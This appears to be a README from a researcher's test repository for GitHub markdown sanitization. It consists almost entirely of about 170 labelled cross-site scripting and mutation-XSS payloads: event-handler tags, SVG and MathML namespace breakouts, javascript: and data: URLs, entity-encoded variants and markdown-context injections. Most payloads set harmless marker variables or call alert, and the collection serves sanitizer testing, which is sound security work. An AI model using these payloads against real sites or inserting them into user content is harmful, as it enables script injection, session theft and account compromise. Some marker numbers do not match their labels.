# ghhunt-w9-13-xss

W9-13: researcher-owned test repo for GitHub markdown/GFM sanitizer and mutation-XSS verification. Each payload below is preceded by a label (`P001`..) and carries a unique marker `window.__mxss_pNNN` (or equivalent).

**P001** [script] raw script tag

<script>window.__mxss_p001=1;alert('mxss_p001')</script>

**P002** [event] img onerror double-quoted

<img src=x onerror="window.__mxss_p002=1;alert('mxss_p002')">

**P003** [event] img onerror mixed-case attribute

<img src=x OnErRoR="window.__mxss_p003=1">

**P004** [event] img onerror single-quoted

<img src='x' onerror='window.__mxss_p004=1'>

**P005** [event] img onerror unquoted

<img src=x onerror=window.__mxss_p005=1>

**P006** [event] img onerror multiline tag

<img
src=x
onerror=window.__mxss_p006=1>

**P007** [event] img slash-separated attrs

<img/src=x/onerror=window.__mxss_p007=1>

**P008** [event] svg onload

<svg onload="window.__mxss_p008=1;alert('mxss_p008')"></svg>

**P009** [event] svg onload slash

<svg/onload=window.__mxss_p009=1>

**P010** [event] svg animate onbegin

<svg><animate onbegin="window.__mxss_p010=1;alert('mxss_p010')" attributeName="x" dur="1s"></animate></svg>

**P011** [event] svg animateTransform onbegin

<svg><animateTransform onbegin=window.__mxss_p011=1></animateTransform></svg>

**P012** [event] svg set onbegin

<svg><set onbegin=window.__mxss_p012=1 attributeName=x></set></svg>

**P013** [event] svg discard onbegin

<svg><discard onbegin=window.__mxss_p013=1></discard></svg>

**P014** [event] details open ontoggle

<details open ontoggle="window.__mxss_p014=1;alert('mxss_p014')">mxss-details-014</details>

**P015** [event] video source onerror

<video><source onerror="window.__mxss_p015=1"></video>

**P016** [event] audio onerror

<audio src=x onerror="window.__mxss_p016=1"></audio>

**P017** [event] marquee onstart

<marquee onstart="window.__mxss_p017=1">mxss-marquee-017</marquee>

**P018** [event] input autofocus onfocus

<input autofocus onfocus="window.__mxss_p018=1">

**P019** [event] body onload

<body onload="window.__mxss_p019=1">

**P020** [event] a onclick with href

<a href="https://example.com/mxss020" onclick="window.__mxss_p020=1">mxss020</a>

**P021** [event] img onerror eval atob

<img src=x onerror="eval(atob('d2luZG93Ll9fbXhzc19wMDIxPTE='))">

**P022** [event] img onerror alert document.domain

<img src=x onerror=alert(document.domain)>

**P023** [svg] svg script inline

<svg><script>window.__mxss_p023=1</script></svg>

**P024** [svg] svg script href data

<svg><script href="data:text/plain,window.__mxss_p024=1"></script></svg>

**P025** [svg] svg a xlink:href javascript

<svg><a xlink:href="javascript:window.__mxss_p025=1"><text>mxss025</text></a></svg>

**P026** [svg] svg a href javascript

<svg><a href="javascript:window.__mxss_p026=1"><text>mxss026</text></a></svg>

**P027** [svg] svg foreignObject img onerror

<svg><foreignObject><img src=x onerror="window.__mxss_p027=1"></foreignObject></svg>

**P028** [svg] svg desc img onerror

<svg><desc><img src=x onerror="window.__mxss_p028=1"></desc></svg>

**P029** [svg] svg title img onerror

<svg><title><img src=x onerror="window.__mxss_p029=1"></title></svg>

**P030** [svg] svg handler xml-events

<svg><handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">window.__mxss_p030=1</handler></svg>

**P031** [svg] svg style img onerror

<svg><style><img src=x onerror="window.__mxss_p031=1"></style></svg>

**P032** [svg] svg p style breakout

<svg></p><style><a id="</style><img src=x onerror=window.__mxss_p032=1>">

**P033** [svg] svg p style g title breakout

<svg><p><style><g title="</style><img src=x onerror=window.__mxss_p033=1>">

**P034** [svg] svg style a id breakout

<svg><style><a id="</style><img src=x onerror=window.__mxss_p034=1>">

**P035** [svg] svg animate href javascript

<svg><a id="mxss035"><text>x</text></a><animate xlink:href="#mxss035" attributeName="href" values="javascript:window.__mxss_p035=1" dur="1s"></animate></svg>

**P036** [math] math/mglyph/style classic 2020

<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=window.__mxss_p036=1>">

**P037** [math] math/mtext/mglyph/style img

<math><mtext><table><mglyph><style><img src=x onerror=window.__mxss_p037=1></style></mglyph></table></mtext></math>

**P038** [math] form/math/mtext/form/mglyph/style classic

<form><math><mtext></form><form><mglyph><style></math><img src onerror=window.__mxss_p038=1>

**P039** [math] math/mtext/mglyph/style direct

<math><mtext><mglyph><style><img src=x onerror=window.__mxss_p039=1></style></mglyph></mtext></math>

**P040** [math] math annotation-xml text/html img

<math><annotation-xml encoding="text/html"><img src=x onerror="window.__mxss_p040=1"></annotation-xml></math>

**P041** [math] math mtext style img

<math><mtext><style><img src=x onerror=window.__mxss_p041=1></style></mtext></math>

**P042** [math] math style img

<math><style><img src=x onerror=window.__mxss_p042=1></style></math>

**P043** [math] math mi mglyph img

<math><mi><mglyph><img src=x onerror=window.__mxss_p043=1></mglyph><mi></math>

**P044** [math] math mtext mglyph style a title breakout

<math><mtext><mglyph><style><a title="</style><img src=x onerror=window.__mxss_p044=1>">

**P045** [math] math mtext mglyph style entity-encoded comment

<math><mtext><table><mglyph><style>&#60;!--</style>&#60;img title="-->&#60;img src=1 onerror=window.__mxss_p045=1>">

**P046** [math] math href javascript

<math href="javascript:window.__mxss_p046=1">mxss046</math>

**P047** [math] math mtext close mglyph style breakout

<math><mtext></mglyph><style></math><img src onerror=window.__mxss_p047=1>

**P048** [math] math maction xlink:href javascript

<math><maction actiontype="statusline" xlink:href="javascript:window.__mxss_p048=1">mxss048</maction></math>

**P049** [mutation] noscript p title breakout

<noscript><p title="</noscript><img src=x onerror=window.__mxss_p049=1>">

**P050** [mutation] noscript style breakout

<noscript><style></noscript><img src=x onerror=window.__mxss_p050=1>

**P051** [mutation] noscript img onerror

<noscript><img src=x onerror="window.__mxss_p051=1"></noscript>

**P052** [mutation] template img onerror

<template><img src=x onerror="window.__mxss_p052=1"></template>

**P053** [mutation] template script

<template><script>window.__mxss_p053=1</script></template>

**P054** [mutation] textarea img onerror

<textarea><img src=x onerror=window.__mxss_p054=1></textarea>

**P055** [mutation] title img onerror

<title><img src=x onerror=window.__mxss_p055=1></title>

**P056** [mutation] xmp img onerror

<xmp><img src=x onerror=window.__mxss_p056=1></xmp>

**P057** [mutation] noembed img onerror

<noembed><img src=x onerror=window.__mxss_p057=1></noembed>

**P058** [mutation] noframes img onerror

<noframes><img src=x onerror=window.__mxss_p058=1></noframes>

**P059** [mutation] select style img

<select><style><img src=x onerror=window.__mxss_p059=1></style></select>

**P060** [mutation] table style img

<table><style><img src=x onerror=window.__mxss_p060=1></style></table>

**P061** [mutation] select option style img

<select><option><style><img src=x onerror=window.__mxss_p061=1></style></option></select>

**P062** [mutation] comment breakout classic

<!--><img src=x onerror=window.__mxss_p062=1>-->

**P063** [mutation] cdata breakout

<![CDATA[><img src=x onerror=window.__mxss_p062c=1>]]>

**P064** [mutation] div style comment breakout

<div><style><!--</style><img src=x onerror=window.__mxss_p063=1>--></div>

**P065** [mutation] svg style entity encoded img

<svg><style>&lt;img src=x onerror=window.__mxss_p064=1&gt;</style></svg>

**P066** [frame] iframe srcdoc script

<iframe srcdoc="<script>parent.__mxss_p065=1</script>"></iframe>

**P067** [frame] iframe srcdoc entity-encoded script

<iframe srcdoc="&#60;script&#62;parent.__mxss_p066=1&#60;/script&#62;"></iframe>

**P068** [frame] iframe src javascript

<iframe src="javascript:parent.__mxss_p067=1"></iframe>

**P069** [frame] iframe src data html

<iframe src="data:text/html,<script>parent.__mxss_p068=1</script>"></iframe>

**P070** [frame] object data javascript

<object data="javascript:window.__mxss_p069=1"></object>

**P071** [frame] embed src javascript

<embed src="javascript:window.__mxss_p070=1">

**P072** [dataurl] img data svg+xml raw

<img src="data:image/svg+xml,<svg onload=window.__mxss_p071=1>">

**P073** [dataurl] img data svg+xml base64

<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">

**P074** [dataurl] a data text/html base64

<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">mxss073-data-link</a>

**P075** [dataurl] img data text/html

<img src="data:text/html,<script>window.__mxss_p074=1</script>">

**P076** [url] md link javascript

[mxss075](./javascript:window.__mxss_p075=1)

**P077** [url] md link javascript direct

[mxss076](javascript:window.__mxss_p076=1)

**P078** [url] md link data url

[mxss077](data:text/html;base64,PHNjcmlwdD53aW5kb3cuX19teHNzX3AwNzc9MTwvc2NyaXB0Pg==)

**P079** [url] a href javascript

<a href="javascript:window.__mxss_p078=1">mxss078</a>

**P080** [url] a href entity javascript

<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;window.__mxss_p079=1">mxss079</a>

**P081** [url] a href hex entity javascript

<a href="&#x6a;avascript:window.__mxss_p080=1">mxss080</a>

**P082** [url] a href html-colon javascript

<a href="javascript&colon;window.__mxss_p081=1">mxss081</a>

**P083** [url] a href mixed-case javascript

<a href="JaVaScRiPt:window.__mxss_p082=1">mxss082</a>

**P084** [url] a href leading space javascript

<a href=" javascript:window.__mxss_p083=1">mxss083</a>

**P085** [url] a href tab entity javascript

<a href="java&#x09;script:window.__mxss_p084=1">mxss084</a>

**P086** [url] a href newline entity javascript

<a href="java&#x0a;script:window.__mxss_p085=1">mxss085</a>

**P087** [url] a href vbscript

<a href="vbscript:msgbox(1)">mxss086</a>

**P088** [url] a href data html

<a href="data:text/html,<script>window.__mxss_p087=1</script>">mxss087</a>

**P089** [url] a href file

<a href="file:///etc/passwd">mxss088</a>

**P090** [url] a href ftp

<a href="ftp://example.com/mxss089">mxss089</a>

**P091** [url] a href mailto

<a href="mailto:mxss090@example.com">mxss090</a>

**P092** [url] a href xmpp

<a href="xmpp:mxss091@example.com">mxss091</a>

**P093** [url] a href git protocol

<a href="git://example.com/mxss092.git">mxss092</a>

**P094** [url] a href protocol-relative

<a href="//example.com/mxss093">mxss093</a>

**P095** [url] md ref link javascript

[mxss094][mxssref]

[mxssref]: javascript:window.__mxss_p094=1

**P096** [url] md image title inject

![mxss095](https://example.com/x.png "title\" onerror=\"window.__mxss_p095=1")

**P097** [url] md image alt inject

![mxss096" onerror="window.__mxss_p096=1](https://example.com/x.png)

**P098** [url] md link angle javascript

[mxss097](<javascript:window.__mxss_p097=1>)

**P099** [url] autolink javascript

<javascript:window.__mxss_p098=1>

**P100** [entity] decimal entity img tag

&#60;img src=x onerror=window.__mxss_p099=1&#62;

**P101** [entity] named entity img tag

&lt;img src=x onerror=window.__mxss_p100=1&gt;

**P102** [entity] hex entity img tag

&#x3c;img src=x onerror=window.__mxss_p101=1&#x3e;

**P103** [entity] double decimal entity img tag

&#38;#60;img src=x onerror=window.__mxss_p102=1&#38;#62;

**P104** [entity] double named entity img tag

&amp;lt;img src=x onerror=window.__mxss_p103=1&amp;gt;

**P105** [entity] double hex entity img tag

&#x26;#x3c;img src=x onerror=window.__mxss_p104=1&#x26;#x3e;

**P106** [entity] decimal entity script tag

&#60;script&#62;window.__mxss_p105=1&#60;/script&#62;

**P107** [entity] partial entity script tag

&#60;&#115;cript&#62;window.__mxss_p106=1&#60;/&#115;cript&#62;

**P108** [entity] entity-encoded svg onload

&#60;svg onload=window.__mxss_p107=1&#62;

**P109** [style] style tag import

<style>@import 'https://example.com/mxss.css';</style>

**P110** [style] style tag background javascript

<style>body{background-image:url(javascript:window.__mxss_p109=1)}</style>

**P111** [style] style tag img onerror

<style><img src=x onerror=window.__mxss_p110=1></style>

**P112** [style] div style attr url javascript

<div style="background-image:url(javascript:window.__mxss_p111=1)">mxss111</div>

**P113** [style] p style expression

<p style="width:expression(window.__mxss_p112=1)">mxss112</p>

**P114** [style] span style data svg

<span style="background:url(data:image/svg+xml,<svg onload=window.__mxss_p113=1>)">mxss113</span>

**P115** [style] link stylesheet

<link rel="stylesheet" href="https://example.com/mxss114.css">

**P116** [misc] meta refresh javascript

<meta http-equiv="refresh" content="0;url=javascript:window.__mxss_p115=1">

**P117** [misc] meta CSP

<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline'">

**P118** [misc] base href javascript

<base href="javascript:/">

**P119** [misc] form action javascript

<form action="javascript:window.__mxss_p118=1"><button>mxss118</button></form>

**P120** [misc] button formaction javascript

<button formaction="javascript:window.__mxss_p119=1">mxss119</button>

**P121** [misc] blockquote cite javascript

<blockquote cite="javascript:window.__mxss_p120=1">mxss120</blockquote>

**P122** [misc] q cite javascript

<q cite="javascript:window.__mxss_p121=1">mxss121</q>

**P123** [misc] del cite javascript

<del cite="javascript:window.__mxss_p122=1">mxss122</del>

**P124** [misc] table background javascript

<table background="javascript:window.__mxss_p123=1"><tr><td>mxss123</td></tr></table>

**P125** [misc] img dynsrc javascript

<img dynsrc="javascript:window.__mxss_p124=1">

**P126** [misc] video poster javascript

<video poster="javascript:window.__mxss_p125=1" width="10"></video>

**P127** [misc] img src javascript

<img src="javascript:window.__mxss_p126=1">

**P128** [misc] img src vbscript

<img src="vbscript:msgbox(1)">

**P129** [misc] form input checkbox allowed

<input type="checkbox" checked> mxss128

**P130** [misc] details summary img

<details><summary>mxss129</summary><img src=x onerror=window.__mxss_p129=1></details>

**P131** [mdctx] heading img onerror

# mxss131 <img src=x onerror=window.__mxss_p131=1>

**P132** [mdctx] bold img onerror

**mxss132 <img src=x onerror=window.__mxss_p132=1>**

**P133** [mdctx] blockquote img onerror

> mxss133 <img src=x onerror=window.__mxss_p133=1>

**P134** [mdctx] list img onerror

- mxss134 <img src=x onerror=window.__mxss_p134=1>

**P135** [mdctx] table cell img onerror

| h |
|---|
| mxss135 <img src=x onerror=window.__mxss_p135=1> |

**P136** [mdctx] code span escaped html

`<img src=x onerror=window.__mxss_p136=1>`

**P137** [mdctx] fenced code escaped html

```
<img src=x onerror=window.__mxss_p137=1>
```

**P138** [mdctx] html block comment inline

<!-- mxss138 comment -->

**P139** [mdctx] inline html comment in text

mxss139 <!-- <img src=x onerror=window.__mxss_p139=1> --> end

**P140** [mutation] plaintext swallow (MUST STAY LAST)

<plaintext><img src=x onerror=window.__mxss_p130=1>


## W9-13 batch 2: closing-tag mutation payloads

**Q001** [mutation] xmp title breakout

<xmp><p title="</xmp><img src=x onerror="window.__mxss_q001=1">">

**Q002** [mutation] noembed title breakout

<noembed><p title="</noembed><img src=x onerror="window.__mxss_q002=1">">

**Q003** [mutation] noframes title breakout

<noframes><p title="</noframes><img src=x onerror="window.__mxss_q003=1">">

**Q004** [mutation] textarea title breakout

<textarea><p title="</textarea><img src=x onerror="window.__mxss_q004=1">">

**Q005** [mutation] title title breakout

<title><p title="</title><img src=x onerror="window.__mxss_q005=1">">

**Q006** [mutation] select title breakout

<select><p title="</select><img src=x onerror="window.__mxss_q006=1">">

**Q007** [mutation] table title breakout

<table><p title="</table><img src=x onerror="window.__mxss_q007=1">">

**Q008** [mutation] math title breakout

<math><p title="</math><img src=x onerror="window.__mxss_q008=1">">

**Q009** [mutation] svg title breakout

<svg><p title="</svg><img src=x onerror="window.__mxss_q009=1">">

**Q010** [mutation] template title breakout

<template><p title="</template><img src=x onerror="window.__mxss_q010=1">">

**Q011** [mutation] style title breakout

<style><p title="</style><img src=x onerror="window.__mxss_q011=1">">

**Q012** [mutation] iframe title breakout

<iframe><p title="</iframe><img src=x onerror="window.__mxss_q012=1">">

**Q013** [math] classic 2020 alert

<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">

**Q014** [math] classic form/math alert

<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>

**Q015** [svg] svg p style a alert

<svg></p><style><a id="</style><img src=x onerror=alert(1)>">

**Q016** [mutation] comment breakout no close

<!--><img src=x onerror="window.__mxss_q016=1">

**Q017** [mutation] comment close prefix

--><img src=x onerror="window.__mxss_q017=1">

**Q018** [mutation] comment bang breakout

<!--!><img src=x onerror="window.__mxss_q018=1">-->

**Q019** [event] img onerror self-closing slash

<img src=x onerror="window.__mxss_q019=1" //>

**Q020** [event] img onerror unclosed tag

<img src=x onerror="window.__mxss_q020=1"

**Q021** [url] a data text html base64

<a href="data:text/html;base64,PHNjcmlwdD53aW5kb3cuX19teHNzX3EyMT0xPC9zY3JpcHQ+">q021</a>

**Q022** [url] a html entity colon javascript

<a href="javascript&#58;window.__mxss_q022=1">q022</a>

**Q023** [url] a amp colon javascript

<a href="javascript&amp;colon;window.__mxss_q023=1">q023</a>

**Q024** [url] a control char entity javascript

<a href="&#14;javascript:window.__mxss_q025=1">q025</a>

**Q025** [event] img entity dot in onerror

<img src=x onerror="window&#46;__mxss_q026=1">

**Q026** [event] paired script after img

<img src=x onerror="window.__mxss_q027=1"><script>window.__mxss_q027b=1</script>

**Q027** [mdctx] task list img onerror

- [ ] <img src=x onerror="window.__mxss_q028=1">

**Q028** [mdctx] GFM alert note img

> [!NOTE]
> <img src=x onerror="window.__mxss_q029=1">

**Q029** [mdctx] heading img quoted onerror

# mxss030 <img src=x onerror="window.__mxss_q030=1">

**Q030** [mdctx] table cell img quoted

| h |
|---|
| q031 <img src=x onerror="window.__mxss_q031=1"> |

**Q031** [mdctx] footnote with img

text[^fn]

[^fn]: <img src=x onerror="window.__mxss_q032=1">

**Q032** [event] details no summary ontoggle quoted

<details ontoggle="window.__mxss_q033=1">q033</details>

**Q033** [svg] svg onload quoted with img

<svg onload="window.__mxss_q034=1"><img src=x onerror="window.__mxss_q035=1"></svg>

**Q034** [event] img onerror case+spaces

<IMG SRC=x ONERROR = "window.__mxss_q036=1">

